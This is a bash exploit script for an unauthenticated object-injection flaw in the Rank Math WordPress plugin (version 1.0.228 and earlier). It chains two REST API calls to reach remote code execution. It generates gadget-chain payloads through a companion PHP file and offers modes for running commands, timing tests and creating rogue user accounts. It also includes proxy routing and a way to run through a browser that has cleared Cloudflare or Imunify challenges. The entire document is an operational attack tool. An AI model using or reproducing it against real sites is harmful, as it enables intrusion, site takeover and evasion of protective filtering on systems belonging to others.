#!/usr/bin/env bash
# Rank Math <=1.0.228 unauth object-injection -> ready RCE channel (two REST calls).
#
# usage:
#   ./rce.sh https://target chain 'current,printf' 'HELLO2691' [NS]
#   ./rce.sh https://target sleep 3 [NS]
#   ./rce.sh https://target user LOGIN PASS EMAIL [NS]
#
# response: STEP1 JSON + STEP2 JSON; chain output appears in step2 response body.
# env:
#   PROXY=socks5h://127.0.0.1:40000   (curl -x)
#   OBJECTID=1                        (valid author/term id)
#   COOKIE='...'                      (if a challenge cookie is required)
#   CDP_PORT=9402                     (run through the browser that cleared the challenge)
set -u
BASE="${1:?target base e.g. https://host}"; shift
[ $# -ge 1 ] || { echo "usage: $0 BASE chain|sleep|user ... [NS]" >&2; exit 2; }
DIR="$(cd "$(dirname "$0")" && pwd)"

# challenged site (Imunify/Cloudflare): run the chain inside the cleared browser
if [ -n "${CDP_PORT:-}" ]; then
  exec python3 "$DIR/rce_cdp.py" --cdp-port "$CDP_PORT" "$BASE" "$@"
fi
GEN="$DIR/gen_payload.php"
T1="$(mktemp)"; T2="$(mktemp)"; trap 'rm -f "$T1" "$T2"' EXIT

php "$GEN" "$@" >"$T1" 2>"$T2" || { echo "payload generation failed" >&2; cat "$T2" >&2; exit 3; }

OID="${OBJECTID:-1}"
# pin objectID in both bodies
python3 - "$T1" "$T2" "$OID" <<'PY'
import json, sys
for f, oid in ((sys.argv[1], sys.argv[3]), (sys.argv[2], sys.argv[3])):
    body = json.load(open(f))
    body["objectID"] = int(oid)
    open(f, "w").write(json.dumps(body, separators=(",", ":")))
PY

CURL=(curl -sk --max-time 40 -H 'Content-Type: application/json' -H 'Accept: application/json')
[ -n "${PROXY:-}" ] && CURL+=(-x "$PROXY")
[ -n "${COOKIE:-}" ] && CURL+=(-H "Cookie: $COOKIE")

echo "[1] updateSchemas -> $BASE"
R1="$("${CURL[@]}" -d @"$T1" "$BASE/wp-json/rankmath/v1/updateSchemas")"
echo "$R1" | head -c 400; echo
MID="$(printf '%s' "$R1" | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("new-1",""))
except Exception: print("")')"
[ -n "$MID" ] || { echo "no meta id; likely not vulnerable / challenge page" >&2; exit 4; }

python3 - "$T2" "$MID" <<'PY'
import json, sys
f = sys.argv[1]; mid = sys.argv[2]
body = json.load(open(f))
body["meta"] = {"rank_math_delete_schema-%s" % mid: "1"}
open(f, "w").write(json.dumps(body, separators=(",", ":")))
PY

echo "[2] updateMeta (trigger) meta_id=$MID"
T0=$(date +%s.%N)
R2="$("${CURL[@]}" -d @"$T2" "$BASE/wp-json/rankmath/v1/updateMeta")"
T1S=$(date +%s.%N)
echo "$R2" | head -c 1200; echo
python3 -c "print('DT=%.2fs' % ($T1S-$T0))"
